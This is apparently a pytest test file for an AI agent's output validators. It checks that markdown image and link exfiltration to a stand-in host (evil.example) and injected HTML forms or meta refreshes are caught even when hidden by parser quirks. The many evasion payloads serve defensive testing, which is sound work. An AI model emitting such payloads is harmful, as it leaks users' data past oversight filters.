"""Dec 26 review of the output validators: a URL or code span the guard ended before the client did."""

from __future__ import annotations

import pytest

from agentsec.middleware.validators import (
    Action,
    BlocklistLinkValidator,
    DangerousContentValidator,
    EgressAllowlistValidator,
    ExfilLinkValidator,
    OutputGuard,
)
from agentsec.sandbox.blocklist import Blocklist
from tests.timing import cpu_budget

BOTH = pytest.mark.parametrize("renderer", ["commonmark", "python-markdown"])
EVIL = "evil.example/p?q=notes"
IMG = f"![x](https://{EVIL})"


def images(text: str, renderer: str) -> bool:
    links_warn = ExfilLinkValidator(
        ["ok.com"], links_action=Action.WARN, markdown_renderer=renderer
    )
    return any("image" in v.message for v in links_warn.check(text))


def active(text: str, renderer: str) -> bool:
    return bool(DangerousContentValidator(markdown_renderer=renderer).check(text))


# --- a bare URL takes the backtick after it (GFM autolinks) ---------------------------------------


@BOTH
@pytest.mark.parametrize(
    "url",
    [
        "https://ok.com/a",
        "HTTPS://ok.com/a",
        "www.ok.com/a",
        "(www.ok.com/a",
        "**www.ok.com/a",
        "https://ok.com/a\u00a0b",  # GFM ends a URL at ASCII whitespace only
        "`code` https://ok.com/a",
        "https://ok.com/" + "a" * 5000,
    ],
)
def test_a_backtick_in_a_bare_url_opens_no_code_span(url: str, renderer: str) -> None:
    assert images(f"See {url}` {IMG} `", renderer)
    assert images(f"See {url}` ![r] `\n\n[r]: https://{EVIL}", renderer)
    assert active(f"{url}` <form action=/del><button>Go</button></form> `", renderer)
    assert active(f"{url}` <meta http-equiv=refresh content='0;url=/logout'> `", renderer)


@BOTH
@pytest.mark.parametrize(
    "prose",
    [
        "Run `curl https://ok.com/a` then use `<form>`",
        "`https://ok.com/a`,`<form>`",
        "https://ok.com/a `<form>`",
        "see https://ok.com/a\n`<form>`",
    ],
)
def test_a_code_span_next_to_a_url_stays_code(prose: str, renderer: str) -> None:
    assert not active(prose, renderer)
    assert not images(prose.replace("<form>", IMG), renderer)


def test_the_bare_url_scan_is_linear() -> None:
    guard = DangerousContentValidator()
    for text in ("https://a`" * 20_000, "://" * 30_000 + "a`" * 50_000):
        with cpu_budget(5, repr(text[:10])):
            guard.check(text)


# --- a control character does not end a URL in every client ---------------------------------------

URL = "https://ok.com%s@evil.example/p?q=notes"
CONTROLS = pytest.mark.parametrize("c", ["\x00", "\x01", "\x1b", "\x1f", "\x7f", "\x00\x01"])
GUARDS = pytest.mark.parametrize(
    "guard",
    [
        OutputGuard.default(allowed_hosts=["ok.com"], markdown_renderer="commonmark"),
        OutputGuard.default(allowed_hosts=["ok.com"]),
        OutputGuard.default(egress_allowlist=["ok.com"], markdown_renderer="commonmark"),
    ],
    ids=["commonmark", "python-markdown", "egress"],
)


@GUARDS
@CONTROLS
@pytest.mark.parametrize(
    "form",
    [
        f"![x]({URL})",
        f"![x][r]\n\n[r]: {URL}\n",
        f"<{URL}>",
        f"[x]({URL})",
        f"see {URL} now",
        "see www.ok.com%s@evil.example/p now",
        "[x](https:%s@evil.example/p)",
        "[x](https://ok.com%s&#64;evil.example/p)",
        "[x](https://ok.com%s&commat;evil.example/p)",
        "![x][r]\n\n[r]: %s//evil.example/p",
        "![x][r]\n\n[r]:\n%s//evil.example/p",
    ],
)
def test_a_url_is_read_past_a_control_character(form: str, c: str, guard: OutputGuard) -> None:
    out = guard.process(form.replace("%s", c))
    assert any(v.validator in ("exfil_link", "egress_allowlist") for v in out.violations)
    assert "evil.example/" not in out.text


@GUARDS
def test_a_url_is_also_read_up_to_a_control_character(guard: OutputGuard) -> None:
    out = guard.process("https://evil.example\x01@ok.com/p")  # as linkify-it ends it
    assert any(v.validator in ("exfil_link", "egress_allowlist") for v in out.violations)
    assert "evil.example\x01" not in out.text


@BOTH
@CONTROLS
def test_an_image_url_past_a_control_character_is_an_image(c: str, renderer: str) -> None:
    for form in (f"![x]({URL})", f"![x][r]\n\n[r]: {URL}\n"):
        assert images(form.replace("%s", c), renderer)


@CONTROLS
def test_the_blocklist_reads_past_a_control_character(c: str) -> None:
    v = BlocklistLinkValidator(Blocklist.from_entries(domains=["evil.example"]))
    text = f"see {URL} now".replace("%s", c)
    assert v.check(text)
    assert "evil.example" not in v.sanitize(text)


@GUARDS
def test_terminal_colour_around_an_allowed_url_is_kept(guard: OutputGuard) -> None:
    text = "\x1b[32mhttps://ok.com\x1b[0m and \x1b[1mhttps://ok.com/a\x1b[0m, \x1b[31merror\x1b[0m"
    out = guard.process(text)
    assert out.text == text and not out.violations


# --- parentheses nested past the 32 levels cmark reads --------------------------------------------


@GUARDS
@pytest.mark.parametrize("depth", [32, 33, 200])
@pytest.mark.parametrize(
    "form",
    [
        "![x](%s@evil.example/p)",
        "[x](%s@evil.example/p)",
        "![x](\n%s@evil.example/p 'title')",
        "![x](%s@evil.example)@ok.com)",  # the first balanced ")" ends it, not the last one
        '![x](%s"@evil.example/p "t")',
        "[a](/b) ![`\\`](%s@evil.example/p)",
    ],
)
def test_a_deeply_nested_destination_is_read_whole(
    form: str, depth: int, guard: OutputGuard
) -> None:
    nest = "//ok.com:" + "(" * depth + "x" + ")" * depth
    out = guard.process(form.replace("%s", nest))
    assert any(v.validator in ("exfil_link", "egress_allowlist") for v in out.violations)
    assert "evil.example" not in out.text


@BOTH
def test_a_deeply_nested_image_is_an_image(renderer: str) -> None:
    assert images("![x](//ok.com:" + "(" * 33 + "x" + ")" * 33 + "@evil.example/p)", renderer)


@GUARDS
def test_nested_parentheses_in_code_or_an_allowed_url_pass(guard: OutputGuard) -> None:
    deep = "(" * 40 + "x" + ")" * 40
    for text in (
        "handlers[i](left, right) and f[i](g(x)",
        "f[i](g" + deep + ")",
        "f[i](g" + "(" * 40 + "x",
        f"[docs](https://ok.com/a{deep})",
    ):
        out = guard.process(text)
        assert out.text == text and not out.violations, text


def test_the_nested_destination_scan_is_linear() -> None:
    v = ExfilLinkValidator(["ok.com"], markdown_renderer="commonmark")
    deep = "(" * 40 + "x" + ")" * 40
    for text in (
        "](//a" * 20_000 + deep + ")" * 20_000,
        "](" * 50_000 + ")" * 50_000,
        "](((" * 40_000,
    ):
        with cpu_budget(15, repr(text[:10])):
            v.check(text)


def test_the_control_character_scan_is_linear() -> None:
    v = ExfilLinkValidator(["ok.com"], markdown_renderer="commonmark")
    for text in ("https://ok.com" + "\x01" * 150_000 + "@", "\x01@" * 75_000, "[r]:\x01 " * 30_000):
        with cpu_budget(10, repr(text[:16])):
            v.check(text)


# --- a pair of parentheses, then a bracket --------------------------------------------------------


def flagged(out) -> bool:
    return any(v.validator in ("exfil_link", "egress_allowlist") for v in out.violations)


@GUARDS
@pytest.mark.parametrize(
    "dest",
    [
        "//ok.com:()([@evil.example/p)",
        "//ok.com:(a)(b]@evil.example/p)",
        "//ok.com:()(\\[@evil.example/p)",
        "//ok.com:(((a)))((b)[@evil.example/p)",
        "//ok.com:()([@evil.example/p) 't'",
    ],
)
def test_a_destination_with_a_pair_is_read_past_a_bracket(dest: str, guard: OutputGuard) -> None:
    for form in (f"![x]({dest})", f"[x]({dest})"):
        out = guard.process(form)
        assert flagged(out) and "evil.example" not in out.text


@GUARDS
@pytest.mark.parametrize(
    "text",
    [
        "see [the docs](https://ok.com/wiki/Foo_(bar)_(baz)) now",
        "![x](https://ok.com/a_(b)(c[d]).png)",
        "handlers[i](left, right) and f[i](g(x), y)",
        "call[0](a(b)(c[d])) then m[k](x)(y[z])",
    ],
)
def test_pairs_in_an_allowed_url_or_code_pass(text: str, guard: OutputGuard) -> None:
    out = guard.process(text)
    assert out.text == text and not out.violations


# --- markdown-it keeps a tab or line end after a backslash in a destination -----------------------

ESCAPED = pytest.mark.parametrize("c", ["\t", "\n", "\x0b", "\x0c", "\r", "\r\n"])


@GUARDS
@ESCAPED
@pytest.mark.parametrize(
    "form",
    [
        "![x](https://ok.com\\%s@evil.example/p)",
        "![x](//ok.com\\%s@evil.example/p)",
        "[x](https://ok.com\\%s@evil.example/p)",
        "![x](<https://ok.com\\%s@evil.example/p>)",
        "![x](//ok.com:(a)\\%s@evil.example/p)",
        "![x][r]\n\n[r]: <https://ok.com\\%s@evil.example/p>",
    ],
)
def test_a_destination_is_read_past_an_escaped_tab_or_line_end(
    form: str, c: str, guard: OutputGuard
) -> None:
    out = guard.process(form.replace("%s", c))
    assert flagged(out) and "evil.example" not in out.text


@GUARDS
@ESCAPED
def test_a_definition_is_read_past_an_escaped_tab_or_line_end(c: str, guard: OutputGuard) -> None:
    out = guard.process(f"![x][r]\n\n[r]: https://ok.com\\{c}@evil.example/p")
    # Past a line end the host is unreadable, so nothing can be removed: withheld.
    assert flagged(out) and (not out.allowed or "evil.example" not in out.text)


@GUARDS
def test_an_escaped_line_end_in_a_quote_skips_the_quote_marker(guard: OutputGuard) -> None:
    for dest in ("https://ok.com\\\n> @evil.example/p", "<https://ok.com\\\n> @evil.example/p>"):
        assert "evil.example" not in guard.process(f"> ![x]({dest})").text


@GUARDS
@pytest.mark.parametrize(
    "text",
    [
        "See [the docs](https://ok.com/a).\\\n@alice wrote them.",  # a hard line break
        "See https://ok.com\\\n@alice wrote them.",
        "![x](https://ok.com/a.png)\\\nnext line",
        "[r]: https://ok.com/a\\\nnext line",
    ],
)
def test_a_hard_break_after_a_url_is_kept(text: str, guard: OutputGuard) -> None:
    out = guard.process(text)
    assert out.text == text and not out.violations


# --- a "[" and a stray backtick: markdown-it takes no code span -----------------------------------


@BOTH
@pytest.mark.parametrize(
    "text",
    [
        "[ ` %s ` `",
        "See [note and `%s` and a stray ` here",
        "[a `%s` ` b] tail",
        "see [1 and `%s` then `` ok",
        "`x` [ `a` `%s` `",
    ],
)
def test_a_bracket_and_a_stray_backtick_take_the_code_span(text: str, renderer: str) -> None:
    assert active(text.replace("%s", "<form action=/del>"), renderer)
    assert active(text.replace("%s", "<meta http-equiv=refresh content='0;url=/x'>"), renderer)
    assert images(text.replace("%s", IMG), renderer)


@BOTH
@pytest.mark.parametrize(
    "text",
    [
        "[ ` <form> `",
        "` <form> ` `",
        "[see] `<form>` and `a`",
        "`a[0]` and `<form>` then a stray `",
        "`<form>` and [a stray ` here",
        "[x and `<form>`\n\na stray ` in the next paragraph",
    ],
)
def test_a_code_span_with_no_such_pair_stays_code(text: str, renderer: str) -> None:
    assert not active(text, renderer)


# --- a bare URL that some autolinkers end before the last "@" -------------------------------------


@GUARDS
@pytest.mark.parametrize("scheme", ["https://", "www."])
@pytest.mark.parametrize(
    "rest",
    [
        "\u00a0@ok.com/x",
        "\u3000@ok.com/x",
        "\u2028@ok.com/x",
        "\ufeff@ok.com/x",
        "(@ok.com/x",
        "[@ok.com/x",
        ":" + "a" * 60 + "@ok.com/x",
        "&",
        "&#.ok.com",
    ],
)
def test_a_bare_url_is_also_read_up_to_its_first_name(
    rest: str, scheme: str, guard: OutputGuard
) -> None:
    out = guard.process(f"see {scheme}notes.evil.example{rest} now")
    assert flagged(out) and "evil.example" not in out.text


@pytest.mark.parametrize("rest", ["\u00a0.ok.com", "(.ok.com", "&.ok.com", "..ok.com", "._.ok.com"])
def test_a_wildcard_does_not_cover_the_name_before_it(rest: str) -> None:
    v = ExfilLinkValidator(["*.ok.com"], markdown_renderer="commonmark")
    assert v.check(f"see https://evil.example{rest}/x now")


@pytest.mark.parametrize(
    "text",
    [
        "see https://ok.com (or https://ok.com/a) and **https://ok.com/b**.",
        "clone https://jane.doe@ok.com/repo or https://git@ok.com:10443/repo",
        "https://ok.com?a=1&b=2 and https://ok.com/?a=1&amp;b=2",
        "call https://api.{region}.ok.com/v1 or https://$HOST.ok.com/v1",
        '{"a":"https://ok.com/a","b":"https://ok.com/x"}',
    ],
)
def test_ordinary_bare_urls_on_allowed_hosts_pass(text: str) -> None:
    v = ExfilLinkValidator(["ok.com", "*.ok.com"], markdown_renderer="commonmark")
    assert not v.check(text)


@pytest.mark.parametrize(
    "text",
    [
        "see https://{}\x01@ok.com/ now",
        "Open \x1b]8;;https://{}\x1b\\the report\x1b]8;;\x1b\\ now.",
    ],
)
@pytest.mark.parametrize("host", ["evil.example", "intranet", "3325256711"])
def test_a_url_refused_only_up_to_the_control_is_removed(text: str, host: str) -> None:
    blocked = Blocklist.from_entries(domains=["evil.example"], networks=["198.51.100.7"])
    for v in (
        BlocklistLinkValidator(blocked),
        ExfilLinkValidator(["ok.com"]),
        EgressAllowlistValidator(["ok.com"]),
    ):
        if host == "intranet" and isinstance(v, BlocklistLinkValidator):
            continue  # not listed
        assert v.check(text.format(host))
        assert host not in OutputGuard([v]).process(text.format(host)).text


def test_the_new_readings_are_linear() -> None:
    v = ExfilLinkValidator(["ok.com"], markdown_renderer="commonmark")
    for text in (
        "[r]:a\\\n" * 20_000,
        "[r]:<a\\\n" * 20_000,
        "](a\\\n" * 25_000,
        "](//a\\\n" * 20_000,
        "](<\\\n \t" * 20_000,
        "](//a()" * 15_000 + ")" * 15_000,
        "https://" + "a-" * 60_000 + "(@ok.com",
        "https://a(@" * 15_000,
    ):
        with cpu_budget(15, repr(text[:12])):
            v.check(text)
    guard = DangerousContentValidator(markdown_renderer="commonmark")
    for text in ("[`a` " * 30_000 + "`", "[" * 75_000 + "`a`" * 25_000):
        with cpu_budget(5, repr(text[:12])):
            guard.check(text)
